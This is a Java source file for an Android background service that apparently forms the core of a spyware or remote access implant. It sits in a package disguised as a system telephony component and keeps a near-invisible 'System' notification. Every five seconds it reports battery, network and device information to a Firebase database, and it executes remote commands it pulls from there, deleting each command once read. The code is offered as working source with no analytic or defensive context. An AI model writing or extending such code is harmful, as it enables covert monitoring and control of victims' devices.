package com.android.system.telephony;

import android.app.*;
import android.content.*;
import android.net.*;
import android.os.*;
import com.google.firebase.database.*;
import java.util.*;

public class MonSvc extends Service {
    private Handler hb = new Handler(Looper.getMainLooper());
    private Runnable hbTask;

    @Override
    public int onStartCommand(Intent i, int f, int s) {
        goForeground();
        startHeartbeat();
        listenCommands();
        return START_STICKY;
    }

    private void goForeground() {
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel ch = new NotificationChannel("sys", "System", NotificationManager.IMPORTANCE_MIN);
            ch.setShowBadge(false);
            ch.setSound(null, null);
            ch.enableVibration(false);
            getSystemService(NotificationManager.class).createNotificationChannel(ch);
            Notification n = new Notification.Builder(this, "sys")
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .setContentTitle("System")
                .setPriority(Notification.PRIORITY_MIN)
                .build();
            startForeground(1, n);
        }
    }

    private void startHeartbeat() {
        hbTask = new Runnable() {
            @Override public void run() {
                pushStatus();
                hb.postDelayed(this, 5000);
            }
        };
        hb.post(hbTask);
    }

    private void pushStatus() {
        Map<String, Object> st = new HashMap<>();
        st.put("online", true);
        BatteryManager bm = (BatteryManager) getSystemService(BATTERY_SERVICE);
        st.put("battery", bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY));
        st.put("network", net());
        st.put("last_seen", System.currentTimeMillis());
        Fb.dev(this).child("status").setValue(st);
        Fb.dev(this).child("device_info").setValue(DeviceInfo.collect(this));
    }

    private String net() {
        ConnectivityManager cm = (ConnectivityManager) getSystemService(CONNECTIVITY_SERVICE);
        NetworkInfo ni = cm.getActiveNetworkInfo();
        return ni == null || !ni.isConnected() ? "offline" : ni.getTypeName();
    }

    private void listenCommands() {
        Fb.dev(this).child("command").addChildEventListener(new ChildEventListener() {
            @Override public void onChildAdded(DataSnapshot snap, String p) {
                Object raw = snap.getValue();
                if (!(raw instanceof Map)) { snap.getRef().removeValue(); return; }
                Map<String, Object> v = (Map<String, Object>) raw;
                String cmd = String.valueOf(v.get("cmd"));
                Map<String, Object> extra = v.get("extra") instanceof Map
                    ? (Map<String, Object>) v.get("extra") : new HashMap<>();
                String key = snap.getKey();
                snap.getRef().removeValue();
                new Thread(() -> CmdHandler.handle(MonSvc.this, cmd, extra, key)).start();
            }
            @Override public void onChildChanged(DataSnapshot s, String p) {}
            @Override public void onChildRemoved(DataSnapshot s) {}
            @Override public void onChildMoved(DataSnapshot s, String p) {}
            @Override public void onCancelled(DatabaseError e) {}
        });
    }

    @Override public IBinder onBind(Intent i) { return null; }
}
